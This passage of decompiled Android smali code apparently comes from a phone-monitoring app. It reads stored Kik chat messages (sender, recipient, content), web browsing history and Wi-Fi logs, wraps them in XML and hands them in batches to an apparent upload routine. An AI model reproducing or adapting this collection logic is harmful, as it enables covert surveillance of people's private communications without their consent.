    iget-object v6, v4, Lj1/u;->b:Ljava/lang/String;

    .line 102
    .line 103
    invoke-static {v6}, Lj1/t;->k(Ljava/lang/String;)Ljava/lang/String;

    .line 104
    .line 105
    .line 106
    move-result-object v6

    .line 107
    invoke-static {v6}, Lj1/t;->o(Ljava/lang/String;)Ljava/lang/String;

    .line 108
    .line 109
    .line 110
    move-result-object v6

    .line 111
    invoke-virtual {v5, v6}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    .line 112
    .line 113
    .line 114
    const-string v6, "</Sender><Recipient>"

    .line 115
    .line 116
    invoke-virtual {v5, v6}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    .line 117
    .line 118
    .line 119
    iget-object v6, v4, Lj1/u;->k:Ljava/lang/String;

    .line 120
    .line 121
    invoke-static {v6}, Lj1/t;->k(Ljava/lang/String;)Ljava/lang/String;

    .line 122
    .line 123
    .line 124
    move-result-object v6

    .line 125
    invoke-virtual {v5, v6}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    .line 126
    .line 127
    .line 128
    const-string v6, "</Recipient><Content>"

    .line 129
    .line 130
    invoke-virtual {v5, v6}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    .line 131
    .line 132
    .line 133
    iget-object v6, v4, Lj1/u;->c:Ljava/lang/String;

    .line 134
    .line 135
    invoke-static {v6}, Lj1/t;->k(Ljava/lang/String;)Ljava/lang/String;

    .line 136
    .line 137
    .line 138
    move-result-object v6

    .line 139
    invoke-virtual {v5, v6}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    .line 140
    .line 141
    .line 142
    const-string v6, "</Content><TimeStamp>"

    .line 143
    .line 144
    invoke-virtual {v5, v6}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    .line 145
    .line 146
    .line 147
    iget-object v6, v4, Lj1/u;->d:Ljava/lang/String;

    .line 148
    .line 149
    const-string v7, ""

    .line 150
    .line 151
    invoke-virtual {v6, v7}, Ljava/lang/String;->equals(Ljava/lang/Object;)Z

    .line 152
    .line 153
    .line 154
    move-result v6

    .line 155
    if-eqz v6, :cond_2

    .line 156
    .line 157
    :goto_1
    move-object v12, v3

    .line 158
    goto :goto_2

    .line 159
    :cond_2
    iget-object v3, v4, Lj1/u;->d:Ljava/lang/String;

    .line 160
    .line 161
    const-string v6, ""

    .line 162
    .line 163
    invoke-virtual {v5, v6}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    .line 164
    .line 165
    .line 166
    iget-object v6, v4, Lj1/u;->d:Ljava/lang/String;

    .line 167
    .line 168
    invoke-static {v6}, Ljava/lang/Long;->parseLong(Ljava/lang/String;)J

    .line 169
    .line 170
    .line 171
    move-result-wide v6

    .line 172
    long-to-double v6, v6

    .line 173
    const-wide v12, 0x3f50624dd2f1a9fcL    # 0.001

    .line 174
    .line 175
    .line 176
    .line 177
    .line 178
    mul-double v6, v6, v12

    .line 179
    .line 180
    double-to-long v6, v6

    .line 181
    invoke-virtual {v5, v6, v7}, Ljava/lang/StringBuilder;->append(J)Ljava/lang/StringBuilder;

    .line 182
    .line 183
    .line 184
    goto :goto_1

    .line 185
    :goto_2
    const-string v3, "</TimeStamp><Flag>"

    .line 186
    .line 187
    invoke-virtual {v5, v3}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    .line 188
    .line 189
    .line 190
    iget-object v3, v4, Lj1/u;->a:Ljava/lang/String;

    .line 191
    .line 192
    const-string v4, "Incoming"

    .line 193
    .line 194
    invoke-virtual {v3, v4}, Ljava/lang/String;->equals(Ljava/lang/Object;)Z

    .line 195
    .line 196
    .line 197
    move-result v3

    .line 198
    xor-int/lit8 v3, v3, 0x1

    .line 199
    .line 200
    invoke-virtual {v5, v3}, Ljava/lang/StringBuilder;->append(I)Ljava/lang/StringBuilder;

    .line 201
    .line 202
    .line 203
    const-string v3, "</Flag><AppName>14</AppName></Conversation>"

    .line 204
    .line 205
    invoke-virtual {v5, v3}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    .line 206
    .line 207
    .line 208
    invoke-virtual {v2, v5}, Ljava/lang/StringBuilder;->append(Ljava/lang/CharSequence;)Ljava/lang/StringBuilder;

    .line 209
    .line 210
    .line 211
    if-nez v11, :cond_5

    .line 212
    .line 213
    invoke-virtual {v2}, Ljava/lang/StringBuilder;->toString()Ljava/lang/String;

    .line 214
    .line 215
    .line 216
    move-result-object v5

    .line 217
    sget-object v6, Ll/e;->o:Ljava/lang/String;

    .line 218
    .line 219
    new-instance v2, Ljava/lang/StringBuilder;

    .line 220
    .line 221
    invoke-direct {v2}, Ljava/lang/StringBuilder;-><init>()V

    .line 222
    .line 223
    .line 224
    const-string v3, " Kik "

    .line 225
    .line 226
    invoke-virtual {v2, v3}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    .line 227
    .line 228
    .line 229
    invoke-virtual {v2, v12}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    .line 230
    .line 231
    .line 232
    invoke-virtual {v2}, Ljava/lang/StringBuilder;->toString()Ljava/lang/String;

    .line 233
    .line 234
    .line 235
    move-result-object v7

    .line 236
    move-object/from16 v2, p3

    .line 237
    .line 238
    move-object v3, p0

    .line 239
    move-object/from16 v4, p2

    .line 240
    .line 241
    invoke-static/range {v2 .. v7}, Lw/f;->W(Landroid/content/Context;Ljava/lang/String;Ljava/lang/String;Ljava/lang/String;Ljava/lang/String;Ljava/lang/String;)Z

    .line 242
    .line 243
    .line 244
    move-result v2

    .line 245
    sput-boolean v2, Lw/f;->g:Z

    .line 246
    .line 247
    new-instance v2, Ljava/lang/StringBuilder;

    .line 248
    .line 249
    invoke-direct {v2}, Ljava/lang/StringBuilder;-><init>()V

    .line 250
    .line 251
    .line 252
    sget-boolean v3, Lw/f;->g:Z

    .line 253
    .line 254
    if-eqz v3, :cond_4

    .line 255
    .line 256
    :cond_3
    :goto_3
    move-object v3, v12

    .line 257
    goto :goto_4

    .line 258
    :cond_4
    sput-boolean v10, Lw/f;->g:Z

    .line 259
    .line 260
    const-string v0, ""
    :try_end_1
    .catchall {:try_start_1 .. :try_end_1} :catchall_0

    .line 261
    .line 262
    monitor-exit v1

    .line 263
    return-object v0

    .line 264
    :cond_5
    :try_start_2
    sget-boolean v3, Lw/f;->g:Z

    .line 265
    .line 266
    if-eqz v3, :cond_3

    .line 267
    .line 268
    rem-int/lit8 v3, v11, 0x64

    .line 269
    .line 270
    if-nez v3, :cond_6

    .line 271
    .line 272
    if-lt v11, v9, :cond_7

    .line 273
    .line 274
    :cond_6
    add-int/lit8 v3, v9, -0x1

    .line 275
    .line 276
    if-ne v11, v3, :cond_3

    .line 277
    .line 278
    :cond_7
    invoke-virtual {v2}, Ljava/lang/StringBuilder;->toString()Ljava/lang/String;

    .line 279
    .line 280
    .line 281
    move-result-object v5

    .line 282
    sget-object v6, Ll/e;->o:Ljava/lang/String;

    .line 283
    .line 284
    new-instance v2, Ljava/lang/StringBuilder;

    .line 285
    .line 286
    invoke-direct {v2}, Ljava/lang/StringBuilder;-><init>()V

    .line 287
    .line 288
    .line 289
    const-string v3, " Kik "

    .line 290
    .line 291
    invoke-virtual {v2, v3}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    .line 292
    .line 293
    .line 294
    invoke-virtual {v2, v12}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    .line 295
    .line 296
    .line 297
    invoke-virtual {v2}, Ljava/lang/StringBuilder;->toString()Ljava/lang/String;

    .line 298
    .line 299
    .line 300
    move-result-object v7

    .line 301
    move-object/from16 v2, p3

    .line 302
    .line 303
    move-object v3, p0

    .line 304
    move-object/from16 v4, p2

    .line 305
    .line 306
    invoke-static/range {v2 .. v7}, Lw/f;->W(Landroid/content/Context;Ljava/lang/String;Ljava/lang/String;Ljava/lang/String;Ljava/lang/String;Ljava/lang/String;)Z

    .line 307
    .line 308
    .line 309
    move-result v2

    .line 310
    sput-boolean v2, Lw/f;->g:Z

    .line 311
    .line 312
    new-instance v2, Ljava/lang/StringBuilder;

    .line 313
    .line 314
    invoke-direct {v2}, Ljava/lang/StringBuilder;-><init>()V

    .line 315
    .line 316
    .line 317
    sget-boolean v3, Lw/f;->g:Z

    .line 318
    .line 319
    if-eqz v3, :cond_8

    .line 320
    .line 321
    goto :goto_3

    .line 322
    :cond_8
    sput-boolean v10, Lw/f;->g:Z

    .line 323
    .line 324
    const-string v0, ""
    :try_end_2
    .catchall {:try_start_2 .. :try_end_2} :catchall_0

    .line 325
    .line 326
    monitor-exit v1

    .line 327
    return-object v0

    .line 328
    :cond_9
    :goto_4
    add-int/lit8 v11, v11, 0x1

    .line 329
    .line 330
    goto/16 :goto_0

    .line 331
    .line 332
    :cond_a
    :try_start_3
    invoke-virtual {v0}, Ljava/util/Vector;->size()I

    .line 333
    .line 334
    .line 335
    move-result v2

    .line 336
    if-lez v2, :cond_b

    .line 337
    .line 338
    sget-boolean v2, Lw/f;->g:Z

    .line 339
    .line 340
    if-eqz v2, :cond_b

    .line 341
    .line 342
    invoke-virtual {v0, v10}, Ljava/util/Vector;->get(I)Ljava/lang/Object;

    .line 343
    .line 344
    .line 345
    move-result-object v0

    .line 346
    check-cast v0, Lj1/u;

    .line 347
    .line 348
    iget-object v0, v0, Lj1/u;->d:Ljava/lang/String;

    .line 349
    .line 350
    invoke-static {v0}, Ln1/f;->X1(Ljava/lang/String;)V

    .line 351
    .line 352
    .line 353
    :cond_b
    const-string v0, ""
    :try_end_3
    .catchall {:try_start_3 .. :try_end_3} :catchall_0

    .line 354
    .line 355
    monitor-exit v1

    .line 356
    return-object v0

    .line 357
    :goto_5
    monitor-exit v1

    .line 358
    throw v0
.end method

.method public static I(Ljava/lang/String;Ljava/lang/String;Ljava/lang/String;Landroid/content/Context;)Ljava/lang/String;
    .locals 15

    .line 1
    invoke-static/range {p3 .. p3}, Ln1/g;->n0(Landroid/content/Context;)Z

    .line 2
    .line 3
    .line 4
    move-result v0

    .line 5
    const-string v1, ""

    .line 6
    .line 7
    if-nez v0, :cond_0

    .line 8
    .line 9
    return-object v1

    .line 10
    :cond_0
    new-instance v0, Ln1/c;

    .line 11
    .line 12
    move-object/from16 v8, p3

    .line 13
    .line 14
    invoke-direct {v0, v8}, Ln1/c;-><init>(Landroid/content/Context;)V

    .line 15
    .line 16
    .line 17
    invoke-static/range {p3 .. p3}, Ln1/f;->z0(Landroid/content/Context;)Z

    .line 18
    .line 19
    .line 20
    invoke-static {}, Ln1/f;->r0()Ljava/lang/String;

    .line 21
    .line 22
    .line 23
    move-result-object v9

    .line 24
    const-string v2, "websitelogs"

    .line 25
    .line 26
    invoke-virtual {v0, v2, v9}, Ln1/c;->A(Ljava/lang/String;Ljava/lang/String;)Ljava/util/Vector;

    .line 27
    .line 28
    .line 29
    move-result-object v0

    .line 30
    invoke-virtual {v0}, Ljava/util/Vector;->size()I

    .line 31
    .line 32
    .line 33
    move-result v10

    .line 34
    if-nez v10, :cond_1

    .line 35
    .line 36
    return-object v1

    .line 37
    :cond_1
    const/4 v11, 0x0

    .line 38
    move-object v2, v1

    .line 39
    const/4 v12, 0x0

    .line 40
    :goto_0
    if-ge v12, v10, :cond_9

    .line 41
    .line 42
    invoke-virtual {v0, v12}, Ljava/util/Vector;->get(I)Ljava/lang/Object;

    .line 43
    .line 44
    .line 45
    move-result-object v3

    .line 46
    check-cast v3, Lj1/u;

    .line 47
    .line 48
    new-instance v4, Ljava/lang/StringBuilder;

    .line 49
    .line 50
    invoke-direct {v4}, Ljava/lang/StringBuilder;-><init>()V

    .line 51
    .line 52
    .line 53
    const-string v5, "<WebHistory><URL>"

    .line 54
    .line 55
    invoke-virtual {v4, v5}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    .line 56
    .line 57
    .line 58
    iget-object v5, v3, Lj1/u;->c:Ljava/lang/String;

    .line 59
    .line 60
    invoke-static {v5}, Lj1/t;->k(Ljava/lang/String;)Ljava/lang/String;

    .line 61
    .line 62
    .line 63
    move-result-object v5

    .line 64
    invoke-static {v5}, Lj1/t;->o(Ljava/lang/String;)Ljava/lang/String;

    .line 65
    .line 66
    .line 67
    move-result-object v5

    .line 68
    invoke-virtual {v4, v5}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    .line 69
    .line 70
    .line 71
    invoke-virtual {v4}, Ljava/lang/StringBuilder;->toString()Ljava/lang/String;

    .line 72
    .line 73
    .line 74
    move-result-object v4

    .line 75
    new-instance v5, Ljava/lang/StringBuilder;

    .line 76
    .line 77
    invoke-direct {v5}, Ljava/lang/StringBuilder;-><init>()V

    .line 78
    .line 79
    .line 80
    invoke-virtual {v5, v4}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    .line 81
    .line 82
    .line 83
    const-string v4, "</URL><Title>"

    .line 84
    .line 85
    invoke-virtual {v5, v4}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    .line 86
    .line 87
    .line 88
    invoke-virtual {v5}, Ljava/lang/StringBuilder;->toString()Ljava/lang/String;

    .line 89
    .line 90
    .line 91
    move-result-object v4

    .line 92
    new-instance v5, Ljava/lang/StringBuilder;

    .line 93
    .line 94
    invoke-direct {v5}, Ljava/lang/StringBuilder;-><init>()V

    .line 95
    .line 96
    .line 97
    invoke-virtual {v5, v4}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    .line 98
    .line 99
    .line 100
    iget-object v4, v3, Lj1/u;->b:Ljava/lang/String;

    .line 101
    .line 102
    invoke-static {v4}, Lj1/t;->k(Ljava/lang/String;)Ljava/lang/String;

    .line 103
    .line 104
    .line 105
    move-result-object v4

    .line 106
    invoke-static {v4}, Lj1/t;->o(Ljava/lang/String;)Ljava/lang/String;

    .line 107
    .line 108
    .line 109
    move-result-object v4

    .line 110
    invoke-virtual {v5, v4}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    .line 111
    .line 112
    .line 113
    invoke-virtual {v5}, Ljava/lang/StringBuilder;->toString()Ljava/lang/String;

    .line 114
    .line 115
    .line 116
    move-result-object v4

    .line 117
    new-instance v5, Ljava/lang/StringBuilder;

    .line 118
    .line 119
    invoke-direct {v5}, Ljava/lang/StringBuilder;-><init>()V

    .line 120
    .line 121
    .line 122
    invoke-virtual {v5, v4}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    .line 123
    .line 124
    .line 125
    const-string v4, "</Title><TimeStamp>"

    .line 126
    .line 127
    invoke-virtual {v5, v4}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    .line 128
    .line 129
    .line 130
    invoke-virtual {v5}, Ljava/lang/StringBuilder;->toString()Ljava/lang/String;

    .line 131
    .line 132
    .line 133
    move-result-object v4

    .line 134
    iget-object v5, v3, Lj1/u;->d:Ljava/lang/String;

    .line 135
    .line 136
    invoke-virtual {v5, v1}, Ljava/lang/String;->equals(Ljava/lang/Object;)Z

    .line 137
    .line 138
    .line 139
    move-result v5

    .line 140
    if-eqz v5, :cond_2

    .line 141
    .line 142
    goto :goto_1

    .line 143
    :cond_2
    new-instance v5, Ljava/lang/StringBuilder;

    .line 144
    .line 145
    invoke-direct {v5}, Ljava/lang/StringBuilder;-><init>()V

    .line 146
    .line 147
    .line 148
    invoke-virtual {v5, v4}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    .line 149
    .line 150
    .line 151
    invoke-virtual {v5, v1}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    .line 152
    .line 153
    .line 154
    iget-object v4, v3, Lj1/u;->d:Ljava/lang/String;

    .line 155
    .line 156
    invoke-static {v4}, Ljava/lang/Long;->valueOf(Ljava/lang/String;)Ljava/lang/Long;

    .line 157
    .line 158
    .line 159
    move-result-object v4

    .line 160
    invoke-virtual {v4}, Ljava/lang/Long;->longValue()J

    .line 161
    .line 162
    .line 163
    move-result-wide v6

    .line 164
    long-to-double v6, v6

    .line 165
    const-wide v13, 0x3f50624dd2f1a9fcL    # 0.001

    .line 166
    .line 167
    .line 168
    .line 169
    .line 170
    mul-double v6, v6, v13

    .line 171
    .line 172
    double-to-long v6, v6

    .line 173
    invoke-virtual {v5, v6, v7}, Ljava/lang/StringBuilder;->append(J)Ljava/lang/StringBuilder;

    .line 174
    .line 175
    .line 176
    invoke-virtual {v5}, Ljava/lang/StringBuilder;->toString()Ljava/lang/String;

    .line 177
    .line 178
    .line 179
    move-result-object v4

    .line 180
    :goto_1
    new-instance v5, Ljava/lang/StringBuilder;

    .line 181
    .line 182
    invoke-direct {v5}, Ljava/lang/StringBuilder;-><init>()V

    .line 183
    .line 184
    .line 185
    invoke-virtual {v5, v4}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    .line 186
    .line 187
    .line 188
    const-string v4, "</TimeStamp><AppName>"

    .line 189
    .line 190
    invoke-virtual {v5, v4}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    .line 191
    .line 192
    .line 193
    invoke-virtual {v5}, Ljava/lang/StringBuilder;->toString()Ljava/lang/String;

    .line 194
    .line 195
    .line 196
    move-result-object v4

    .line 197
    iget-object v3, v3, Lj1/u;->a:Ljava/lang/String;

    .line 198
    .line 199
    invoke-static {v3}, Ln1/a;->a(Ljava/lang/String;)Ljava/lang/String;

    .line 200
    .line 201
    .line 202
    move-result-object v3

    .line 203
    new-instance v5, Ljava/lang/StringBuilder;

    .line 204
    .line 205
    invoke-direct {v5}, Ljava/lang/StringBuilder;-><init>()V

    .line 206
    .line 207
    .line 208
    invoke-virtual {v5, v4}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    .line 209
    .line 210
    .line 211
    invoke-virtual {v5, v3}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    .line 212
    .line 213
    .line 214
    invoke-virtual {v5}, Ljava/lang/StringBuilder;->toString()Ljava/lang/String;

    .line 215
    .line 216
    .line 217
    move-result-object v3

    .line 218
    new-instance v4, Ljava/lang/StringBuilder;

    .line 219
    .line 220
    invoke-direct {v4}, Ljava/lang/StringBuilder;-><init>()V

    .line 221
    .line 222
    .line 223
    invoke-virtual {v4, v3}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    .line 224
    .line 225
    .line 226
    const-string v3, "</AppName></WebHistory>"

    .line 227
    .line 228
    invoke-virtual {v4, v3}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    .line 229
    .line 230
    .line 231
    invoke-virtual {v4}, Ljava/lang/StringBuilder;->toString()Ljava/lang/String;

    .line 232
    .line 233
    .line 234
    move-result-object v3

    .line 235
    new-instance v4, Ljava/lang/StringBuilder;

    .line 236
    .line 237
    invoke-direct {v4}, Ljava/lang/StringBuilder;-><init>()V

    .line 238
    .line 239
    .line 240
    invoke-virtual {v4, v2}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    .line 241
    .line 242
    .line 243
    invoke-virtual {v4, v3}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    .line 244
    .line 245
    .line 246
    invoke-virtual {v4}, Ljava/lang/StringBuilder;->toString()Ljava/lang/String;

    .line 247
    .line 248
    .line 249
    move-result-object v5

    .line 250
    const-string v2, "\n"

    .line 251
    .line 252
    const-string v3, " webhistory "

    .line 253
    .line 254
    if-nez v12, :cond_4

    .line 255
    .line 256
    sget-object v6, Ll/e;->p:Ljava/lang/String;

    .line 257
    .line 258
    new-instance v4, Ljava/lang/StringBuilder;

    .line 259
    .line 260
    invoke-direct {v4}, Ljava/lang/StringBuilder;-><init>()V

    .line 261
    .line 262
    .line 263
    invoke-virtual {v4, v3}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    .line 264
    .line 265
    .line 266
    invoke-virtual {v4, v9}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    .line 267
    .line 268
    .line 269
    invoke-virtual {v4, v2}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    .line 270
    .line 271
    .line 272
    invoke-virtual {v4}, Ljava/lang/StringBuilder;->toString()Ljava/lang/String;

    .line 273
    .line 274
    .line 275
    move-result-object v7

    .line 276
    move-object/from16 v2, p3

    .line 277
    .line 278
    move-object v3, p0

    .line 279
    move-object/from16 v4, p2

    .line 280
    .line 281
    invoke-static/range {v2 .. v7}, Lw/f;->W(Landroid/content/Context;Ljava/lang/String;Ljava/lang/String;Ljava/lang/String;Ljava/lang/String;Ljava/lang/String;)Z

    .line 282
    .line 283
    .line 284
    move-result v2

    .line 285
    sput-boolean v2, Lw/f;->g:Z

    .line 286
    .line 287
    sget-boolean v2, Lw/f;->g:Z

    .line 288
    .line 289
    if-eqz v2, :cond_3

    .line 290
    .line 291
    :goto_2
    move-object v2, v1

    .line 292
    goto :goto_3

    .line 293
    :cond_3
    sput-boolean v11, Lw/f;->g:Z

    .line 294
    .line 295
    return-object v1

    .line 296
    :cond_4
    sget-boolean v4, Lw/f;->g:Z

    .line 297
    .line 298
    if-eqz v4, :cond_8

    .line 299
    .line 300
    rem-int/lit8 v4, v12, 0x64

    .line 301
    .line 302
    if-nez v4, :cond_5

    .line 303
    .line 304
    if-lt v12, v10, :cond_6

    .line 305
    .line 306
    :cond_5
    add-int/lit8 v4, v10, -0x1

    .line 307
    .line 308
    if-ne v12, v4, :cond_8

    .line 309
    .line 310
    :cond_6
    sget-object v6, Ll/e;->p:Ljava/lang/String;

    .line 311
    .line 312
    new-instance v4, Ljava/lang/StringBuilder;

    .line 313
    .line 314
    invoke-direct {v4}, Ljava/lang/StringBuilder;-><init>()V

    .line 315
    .line 316
    .line 317
    invoke-virtual {v4, v3}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    .line 318
    .line 319
    .line 320
    invoke-virtual {v4, v9}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    .line 321
    .line 322
    .line 323
    invoke-virtual {v4, v2}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    .line 324
    .line 325
    .line 326
    invoke-virtual {v4}, Ljava/lang/StringBuilder;->toString()Ljava/lang/String;

    .line 327
    .line 328
    .line 329
    move-result-object v7

    .line 330
    move-object/from16 v2, p3

    .line 331
    .line 332
    move-object v3, p0

    .line 333
    move-object/from16 v4, p2

    .line 334
    .line 335
    invoke-static/range {v2 .. v7}, Lw/f;->W(Landroid/content/Context;Ljava/lang/String;Ljava/lang/String;Ljava/lang/String;Ljava/lang/String;Ljava/lang/String;)Z

    .line 336
    .line 337
    .line 338
    move-result v2

    .line 339
    sput-boolean v2, Lw/f;->g:Z

    .line 340
    .line 341
    sget-boolean v2, Lw/f;->g:Z

    .line 342
    .line 343
    if-eqz v2, :cond_7

    .line 344
    .line 345
    goto :goto_2

    .line 346
    :cond_7
    sput-boolean v11, Lw/f;->g:Z

    .line 347
    .line 348
    return-object v1

    .line 349
    :cond_8
    move-object v2, v5

    .line 350
    :goto_3
    add-int/lit8 v12, v12, 0x1

    .line 351
    .line 352
    goto/16 :goto_0

    .line 353
    .line 354
    :cond_9
    sget-boolean v2, Lw/f;->g:Z

    .line 355
    .line 356
    if-eqz v2, :cond_a

    .line 357
    .line 358
    invoke-virtual {v0}, Ljava/util/Vector;->size()I

    .line 359
    .line 360
    .line 361
    move-result v2

    .line 362
    if-lez v2, :cond_a

    .line 363
    .line 364
    invoke-virtual {v0, v11}, Ljava/util/Vector;->get(I)Ljava/lang/Object;

    .line 365
    .line 366
    .line 367
    move-result-object v0

    .line 368
    check-cast v0, Lj1/u;

    .line 369
    .line 370
    iget-object v0, v0, Lj1/u;->d:Ljava/lang/String;

    .line 371
    .line 372
    invoke-static {v0}, Ln1/f;->U1(Ljava/lang/String;)V

    .line 373
    .line 374
    .line 375
    :cond_a
    return-object v1
.end method

.method public static J(Ljava/lang/String;Ljava/lang/String;Landroid/content/Context;)V
    .locals 13

    .line 1
    const-string v0, ""

    .line 2
    .line 3
    :try_start_0
    invoke-static {p2}, Ln1/g;->n0(Landroid/content/Context;)Z

    .line 4
    .line 5
    .line 6
    move-result v1

    .line 7
    if-nez v1, :cond_0

    .line 8
    .line 9
    return-void

    .line 10
    :cond_0
    new-instance v1, Ln1/c;

    .line 11
    .line 12
    invoke-direct {v1, p2}, Ln1/c;-><init>(Landroid/content/Context;)V

    .line 13
    .line 14
    .line 15
    const-string v2, "WifiLogsV2"

    .line 16
    .line 17
    invoke-static {}, Ln1/g;->m0()Ljava/lang/String;

    .line 18
    .line 19
    .line 20
    move-result-object v3

    .line 21
    invoke-virtual {v1, v2, v3, v0}, Ln1/c;->E(Ljava/lang/String;Ljava/lang/String;Ljava/lang/String;)Ljava/util/Vector;

    .line 22
    .line 23
    .line 24
    move-result-object v1

    .line 25
    invoke-virtual {v1}, Ljava/util/Vector;->size()I

    .line 26
    .line 27
    .line 28
    move-result v2

    .line 29
    if-nez v2, :cond_1

    .line 30
    .line 31
    return-void

    .line 32
    :cond_1
    const/4 v2, 0x0

    .line 33
    move-object v7, v0

    .line 34
    const/4 v3, 0x0

    .line 35
    :goto_0
    invoke-virtual {v1}, Ljava/util/Vector;->size()I

    .line 36
    .line 37
    .line 38
    move-result v4

    .line 39
    if-ge v3, v4, :cond_5

    .line 40
    .line 41
    invoke-virtual {v1, v3}, Ljava/util/Vector;->get(I)Ljava/lang/Object;

    .line 42
    .line 43
    .line 44
    move-result-object v4

    .line 45
    check-cast v4, Lj1/u;

    .line 46
    .line 47
    iget-object v5, v4, Lj1/u;->d:Ljava/lang/String;

    .line 48
    .line 49
    invoke-static {v5}, Ljava/lang/Long;->parseLong(Ljava/lang/String;)J

    .line 50
    .line 51
    .line 52
    move-result-wide v5

    .line 53
    new-instance v8, Ljava/lang/StringBuilder;

    .line 54
    .line 55
    invoke-direct {v8}, Ljava/lang/StringBuilder;-><init>()V

    .line 56
    .line 57
    .line 58
    invoke-virtual {v8, v0}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    .line 59
    .line 60
    .line 61
    invoke-virtual {v8, v5, v6}, Ljava/lang/StringBuilder;->append(J)Ljava/lang/StringBuilder;

    .line 62
    .line 63
    .line 64
    invoke-virtual {v8}, Ljava/lang/StringBuilder;->toString()Ljava/lang/String;

    .line 65
    .line 66
    .line 67
    move-result-object v8

    .line 68
    iget-object v9, v4, Lj1/u;->n:Ljava/lang/String;

    .line 69
    .line 70
    invoke-static {v9}, Landroid/text/TextUtils;->isEmpty(Ljava/lang/CharSequence;)Z

    .line 71
    .line 72
    .line 73
    move-result v9

    .line 74
    if-eqz v9, :cond_2

    .line 75
    .line 76
    invoke-static {}, Ljava/lang/System;->currentTimeMillis()J

    .line 77
    .line 78
    .line 79
    move-result-wide v9

    .line 80
    long-to-double v9, v9

    .line 81
    const-wide v11, 0x3f50624dd2f1a9fcL    # 0.001

    .line 82
    .line 83
    .line 84
    .line 85
    .line 86
    mul-double v9, v9, v11

    .line 87
    .line 88
    long-to-double v5, v5

    .line 89
    sub-double/2addr v9, v5

    .line 90
    double-to-long v5, v9

    .line 91
    goto :goto_1

    .line 92
    :catch_0
    move-exception p0

    .line 93
    goto/16 :goto_3

    .line 94
    .line 95
    :cond_2
    iget-object v9, v4, Lj1/u;->n:Ljava/lang/String;

    .line 96
    .line 97
    invoke-static {v9}, Ljava/lang/Long;->parseLong(Ljava/lang/String;)J

    .line 98
    .line 99
    .line 100
    move-result-wide v9

    .line 101
    sub-long v5, v9, v5

    .line 102
    .line 103
    :goto_1
    iget-object v9, v4, Lj1/u;->j:Ljava/lang/String;

    .line 104
    .line 105
    invoke-static {v9}, Landroid/text/TextUtils;->isEmpty(Ljava/lang/CharSequence;)Z

    .line 106
    .line 107
    .line 108
    move-result v9

    .line 109
    if-nez v9, :cond_3

    .line 110
    .line 111
    iput-object v0, v4, Lj1/u;->m:Ljava/lang/String;

    .line 112
    .line 113
    :cond_3
    const-string v9, "<Wifi><Name>"

    .line 114
    .line 115
    new-instance v10, Ljava/lang/StringBuilder;

    .line 116
    .line 117
    invoke-direct {v10}, Ljava/lang/StringBuilder;-><init>()V

    .line 118
    .line 119
    .line 120
    invoke-virtual {v10, v9}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    .line 121
    .line 122
    .line 123
    iget-object v9, v4, Lj1/u;->c:Ljava/lang/String;

    .line 124
    .line 125
    invoke-static {v9}, Lj1/t;->k(Ljava/lang/String;)Ljava/lang/String;

    .line 126
    .line 127
    .line 128
    move-result-object v9

    .line 129
    invoke-virtual {v10, v9}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    .line 130
    .line 131
    .line 132
    invoke-virtual {v10}, Ljava/lang/StringBuilder;->toString()Ljava/lang/String;

    .line 133
